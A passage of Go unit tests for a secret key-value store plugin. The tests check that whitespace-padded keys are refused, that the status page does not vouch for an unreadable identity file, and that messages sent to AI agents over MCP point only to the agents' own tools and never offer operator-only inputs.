			t.Errorf("%q was refused: %v", key, verr)
		}
	}
}

// The key a grant was judged on is the key written. set and rename trimmed
// the name they were given, so a call on "prod/db " — its own record to the
// gate, since a record is compared as the call spells it — wrote prod/db,
// which is not the record anybody granted or approved. A name with white
// space around it is refused instead, and a key looked up is looked up as
// given, as get and rm always did.
func TestAKeyIsWrittenAsTheCallNamesItOrNotAtAll(t *testing.T) {
	setup(t)
	nbsp := string(rune(0xa0))
	for _, key := range []string{"prod/db ", " prod/db", "prod/db" + nbsp, "prod/db\t", "   "} {
		_, err := runSet(context.Background(), req(map[string]any{"key": key, "value": "s3cret"}, false))
		var verr *view.Error
		if !errors.As(err, &verr) || verr.Code != "kv.set.padded" {
			t.Errorf("kv set %q: err = %v, want kv.set.padded", key, err)
		}
	}
	text(t, runSet, map[string]any{"key": "db", "value": "s3cret"}, false)
	if _, err := runGet(context.Background(), req(map[string]any{"key": "prod/db"}, false)); err == nil {
		t.Fatal("a refused set wrote the trimmed name")
	}
	_, err := runRename(context.Background(), req(map[string]any{"key": "db", "new-name": "db2 "}, false))
	var verr *view.Error
	if !errors.As(err, &verr) || verr.Code != "kv.set.padded" {
		t.Errorf("kv rename onto %q: err = %v, want kv.set.padded", "db2 ", err)
	}
	_, err = runRename(context.Background(), req(map[string]any{"key": " db", "new-name": "db2"}, false))
	if !errors.As(err, &verr) || verr.Code != "kv.notfound" {
		t.Errorf("kv rename of %q: err = %v, want the key looked up as given", " db", err)
	}
}

// **An identity this cannot open is not an identity that opens the store.**
//
// lockedKey answers false for a file it could not read — deliberately, since
// "is it passphrase-protected" is a question about a key it managed to parse,
// and its own comment says the unreadable case is reported elsewhere. But
// unlockAvailability tested `!lockedKey(p)` before anything else, so that
// false arrived as "yes — identity <path>": a status page telling the
// operator their key unlocks the store while naming a path that is not there.
func TestStatusDoesNotPromiseAnIdentityItCannotRead(t *testing.T) {
	missing := filepath.Join(t.TempDir(), "not-there")
	got := unlockAvailability(req(map[string]any{"identity": missing}, false), modeKeys)
	if strings.HasPrefix(got, "yes") {
		t.Errorf("unlock = %q for an identity that is not on disk", got)
	}
	if !strings.Contains(got, missing) {
		t.Errorf("unlock = %q, want it to name the path it could not read", got)
	}
}

// An agent reading kv's refusals and pages is sent to the tools and arguments
// it has, never to a flag or an `rta` command line — and never to an input
// only the operator can give: file, identity and recipient are Local, so no
// agent's schema has them.
func TestKvSpeaksToAnAgentInItsOwnTerms(t *testing.T) {
	setup(t)
	mcp := func(values map[string]any) plugin.Request { return req(values, false).WithSurface(plugin.SurfaceMCP) }
	text(t, runSet, map[string]any{"key": "db", "value": "s3cret"}, false)
	text(t, runSet, map[string]any{"key": "db2", "value": "other"}, false)

	for name, tc := range map[string]struct {
		run  plugin.Handler
		req  plugin.Request
		want string
	}{
		"no such key": {runGet, mcp(map[string]any{"key": "nope"}), "the `kv_list` tool lists every key"},
		"no value": {runSet, mcp(map[string]any{"key": "db"}),
			`give the "value" argument — or the "description" argument or the "kind" argument to change`},
		"a rename onto a key": {runRename, mcp(map[string]any{"key": "db", "new-name": "db2"}),
			"remove that first: `kv_rm {\"key\":\"db2\"}`"},
	} {
		_, err := tc.run(context.Background(), tc.req)
		verr := view.AsError(err, "x")
		if err == nil {
			t.Errorf("%s: not refused", name)
			continue
		}
		said := verr.Message + " — " + verr.Hint
		if strings.Contains(said, "--") || strings.Contains(said, "`rta ") || strings.Contains(said, "file") {
			t.Errorf("%s: an agent was told %q", name, said)
		}
		if tc.want != "" && !strings.Contains(verr.Hint, tc.want) {
			t.Errorf("%s: hint %q, want %q", name, verr.Hint, tc.want)
		}
	}

	v, err := runShow(context.Background(), mcp(map[string]any{"key": "db"}))
	if err != nil {
		t.Fatal(err)
	}
	pairs := map[string]string{}
	for _, p := range v.(view.KeyValue).Pairs {
		pairs[p.Key] = p.Value
	}
	if _, ok := pairs["copy"]; ok {
		t.Errorf("an agent was offered kv.copy, which is no tool of its own: %v", pairs)
	}
	if pairs["reveal"] != `kv_get {"key":"db"}` {
		t.Errorf("reveal = %q, want the kv_get call", pairs["reveal"])
	}

	// A passphrase store's way to a held key is recipient, which is Local:
	// the agent is handed the operator's command, never a kv_rekey call
	// whose recipient argument would be dropped unread.
	v, err = runRecipients(context.Background(), mcp(nil))
	if err != nil {
		t.Fatal(err)
	}
	if got := v.(view.Table).Empty; !strings.Contains(got, "ask the operator to run `rta kv rekey --only --recipient ") ||
		strings.Contains(got, `"recipient":`) || !strings.Contains(got, `kv_rekey {"generate":true,"only":true}`) {
		t.Errorf("recipients of a passphrase store over MCP = %q", got)
	}
}

// Before there is a store, an agent is offered what it can call — kv_init
// with generate, kv_set — and a key already held as the operator's to name,
// identity being Local. Every placeholder reaches it as written.
func TestNoStoreYetSpeaksToAnAgentInItsOwnTerms(t *testing.T) {
	setup(t)
	mcp := req(nil, false).WithSurface(plugin.SurfaceMCP)
	v, err := runRecipients(context.Background(), mcp)
	if err != nil {
		t.Fatal(err)
	}
	got := v.(view.Table).Empty
	for _, want := range []string{`kv_init {"generate":true}`, `kv_set {"key":"<key>","value":"<value>"}`,
		"ask the operator to run `rta kv init --identity "} {
		if !strings.Contains(got, want) {
			t.Errorf("no store over MCP = %q, want it to say %q", got, want)
		}
	}
	if strings.Contains(got, `"identity":`) {
		t.Errorf("an agent was offered an identity argument no schema of its has: %q", got)
	}
	v, err = runStatus(context.Background(), mcp)
	if err != nil {
		t.Fatal(err)
	}
	for _, p := range v.(view.KeyValue).Pairs {
		if p.Key == "state" && p.Value != "no store yet — the `kv_set` tool creates it the first time it runs" {
			t.Errorf("state over MCP = %q", p.Value)
		}
	}
}
